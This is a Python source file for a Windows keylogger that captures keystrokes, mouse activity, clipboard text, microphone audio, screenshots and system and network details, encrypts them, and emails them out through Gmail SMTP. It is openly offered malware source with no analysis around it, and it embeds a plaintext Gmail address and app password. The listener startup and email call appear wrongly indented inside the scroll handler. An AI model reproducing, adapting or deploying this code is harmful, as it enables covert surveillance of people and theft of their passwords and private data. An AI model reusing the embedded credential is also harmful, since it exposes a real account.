import os
import time
import threading
import logging
import socket
import platform
import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
from pynput import keyboard, mouse
import win32clipboard
from PIL import ImageGrab
import numpy as np
from scipy.io.wavfile import write
import sounddevice as sd
from cryptography.fernet import Fernet
from requests import get

# === Setup Paths ===
file_directory = "D:\\Keylogger\\Python"
os.makedirs(file_directory, exist_ok=True)

log_file = os.path.join(file_directory, "log.txt")
system_info_path = os.path.join(file_directory, "systeminfo.txt")
clipboard_info_path = os.path.join(file_directory, "clipboard.txt")
audio_file_path = os.path.join(file_directory, "audio.wav")
screenshot_path = os.path.join(file_directory, "screenshot.png")
key_path = os.path.join(file_directory, "encryption.key")

# === Email Config ===
email_address = "completekeyloggerproject7@gmail.com"
password = "nqee muqg ndbf dong"
toaddr = "completekeyloggerproject7@gmail.com"

# === Generate & Load Key ===
if not os.path.exists(key_path):
    with open(key_path, "wb") as key_file:
        key_file.write(Fernet.generate_key())
with open(key_path, "rb") as key_file:
    key = key_file.read()
fernet = Fernet(key)

# === Logging ===
logging.basicConfig(
    filename=os.path.join(file_directory, "debug.log"),
    level=logging.DEBUG,
    format="%(asctime)s - %(levelname)s - %(message)s"
)

# === Utility Functions ===
def encrypt_and_save(data, path):
    try:
        encrypted = fernet.encrypt(data.encode() if isinstance(data, str) else data)
        with open(path, "wb") as f:
            f.write(encrypted)
    except Exception as e:
        logging.error(f"Encryption error for {path}: {e}", exc_info=True)

def send_email():
    try:
        msg = MIMEMultipart()
        msg['From'] = email_address
        msg['To'] = toaddr
        msg['Subject'] = "Keylogger Logs"

        body = "Attached are the encrypted logs."
        msg.attach(MIMEText(body, 'plain'))

        for file_path in [log_file, system_info_path, clipboard_info_path, audio_file_path, screenshot_path]:
            if os.path.exists(file_path):
                with open(file_path, 'rb') as attachment:
                    part = MIMEBase('application', 'octet-stream')
                    part.set_payload(attachment.read())
                    encoders.encode_base64(part)
                    part.add_header('Content-Disposition', f"attachment; filename={os.path.basename(file_path)}")
                    msg.attach(part)

        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(email_address, password)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        logging.error("Email sending error", exc_info=True)

# === Data Capture ===
def computer_information():
    try:
        hostname = socket.gethostname()
        IPAddr = socket.gethostbyname(hostname)
        public_ip = get("https://api.ipify.org").text
        info = (f"Hostname: {hostname}\n"
                f"Private IP: {IPAddr}\n"
                f"Public IP: {public_ip}\n"
                f"Processor: {platform.processor()}\n"
                f"System: {platform.system()} {platform.version()}\n"
                f"Machine: {platform.machine()}\n")
        encrypt_and_save(info, system_info_path)
    except Exception as e:
        logging.error("System info error", exc_info=True)

computer_information()

def copy_clipboard():
    try:
        win32clipboard.OpenClipboard()
        if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
            pasted_data = win32clipboard.GetClipboardData()
        else:
            pasted_data = "No text found."
        win32clipboard.CloseClipboard()
        encrypt_and_save(f"Clipboard Data:\n{pasted_data}\n", clipboard_info_path)
    except Exception as e:
        logging.error("Clipboard error", exc_info=True)
copy_clipboard()

def record_audio():
    try:
        fs = 44100
        duration = 10
        audio_data = sd.rec(int(duration * fs), samplerate=fs, channels=2, dtype=np.int16)
        sd.wait()
        write(audio_file_path, fs, audio_data)
        with open(audio_file_path, "rb") as f:
            encrypt_and_save(f.read(), audio_file_path)
    except Exception as e:
        logging.error("Audio recording failed", exc_info=True)
record_audio()

def capture_screenshot():
    try:
        screenshot = ImageGrab.grab()
        screenshot.save(screenshot_path)
        with open(screenshot_path, "rb") as f:
            encrypt_and_save(f.read(), screenshot_path)
    except Exception as e:
        logging.error("Screenshot error", exc_info=True)
capture_screenshot()

def reset_log():
    encrypt_and_save("New Logging Session\n", log_file)
    threading.Timer(300, reset_log).start()
reset_log()
def on_press(key):
    try:
        log = f"Key '{key.char}' pressed\n"
    except AttributeError:
        log = f"Special Key '{key}' pressed\n"
    with open(log_file, "ab") as f:
        f.write(fernet.encrypt(log.encode()))

def on_release(key):
    if key == keyboard.Key.esc:
        return False

def on_move(x, y):
    log = f"Mouse moved to ({x}, {y})\n"
    with open(log_file, "ab") as f:
        f.write(fernet.encrypt(log.encode()))

def on_click(x, y, button, pressed):
    if pressed:
        log = f"Mouse clicked at ({x}, {y}) with {button}\n"
        with open(log_file, "ab") as f:
            f.write(fernet.encrypt(log.encode()))

def on_scroll(x, y, dx, dy):
    log = f"Scrolled at ({x}, {y}) {'up' if dy > 0 else 'down'}\n"
    with open(log_file, "ab") as f:
        f.write(fernet.encrypt(log.encode()))


    # Start Listeners
    with keyboard.Listener(on_press=on_press, on_release=on_release) as key_listener, \
         mouse.Listener(on_move=on_move, on_click=on_click, on_scroll=on_scroll) as mouse_listener:
        key_listener.join()
        mouse_listener.join()

    send_email()
